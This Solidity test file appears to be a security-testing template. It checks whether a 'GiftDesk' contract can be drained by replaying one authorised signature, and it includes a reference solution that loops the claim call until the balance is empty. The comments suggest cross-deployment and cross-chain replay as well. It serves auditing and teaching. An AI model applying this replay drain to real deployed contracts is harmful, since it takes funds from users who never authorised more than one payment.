// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {GiftDesk} from "../src/GiftDesk.sol";

interface Vm {
    function deal(address who, uint256 amount) external;
    function startPrank(address who) external;
    function stopPrank() external;
    function addr(uint256 privateKey) external returns (address);
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
}

// RECIPE FL-R-004: signature-replay harness.
//
// Tests whether one valid signature can be used more than once. The scenario
// produces a single legitimate signature; the attempt submits it repeatedly.

abstract contract ReplayScenario {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant PLAYER = address(0xA11CE);
    uint256 internal constant SIGNER_KEY = 0xA11CE5EED; // a test key that exists only in this scenario
    uint256 internal constant GIFT = 1 ether;
    uint256 internal constant DESK_FUNDS = 5 ether;
    GiftDesk internal desk;

    // The one signature the player was legitimately given.
    uint8 internal v;
    bytes32 internal r;
    bytes32 internal s;

    /// CHANGE (1): build exactly the message your contract verifies.
    function _digest(address who, uint256 amount) internal pure returns (bytes32) {
        return keccak256(abi.encodePacked(who, amount));
    }

    // 1. Scenario: the desk holds 5 ETH; the signer authorised ONE gift of 1 ETH to the player.
    function setUp() public {
        vm.deal(address(this), DESK_FUNDS);
        desk = new GiftDesk{value: DESK_FUNDS}(vm.addr(SIGNER_KEY));
        (v, r, s) = vm.sign(SIGNER_KEY, _digest(PLAYER, GIFT));
    }

    // 2. Win condition: the player took everything, not just the one gift that was authorised.
    function _isSolved() internal view returns (bool) {
        return address(desk).balance == 0 && PLAYER.balance == DESK_FUNDS;
    }

    // 3. The attempt.
    function _attempt() internal virtual;

    function test_solved() public {
        require(!_isSolved(), "scenario must start unsolved");
        vm.startPrank(PLAYER);
        _attempt();
        vm.stopPrank();
        require(_isSolved(), "win condition not met");
    }
}

contract ReferenceSolution is ReplayScenario {
    function _attempt() internal override {
        // CHANGE (2): replay on the same contract (missing nonce). Also try the same
        // signature on a second deployment and on another chain id (missing domain separation).
        while (address(desk).balance >= GIFT) {
            desk.claim(GIFT, v, r, s);
        }
    }
}
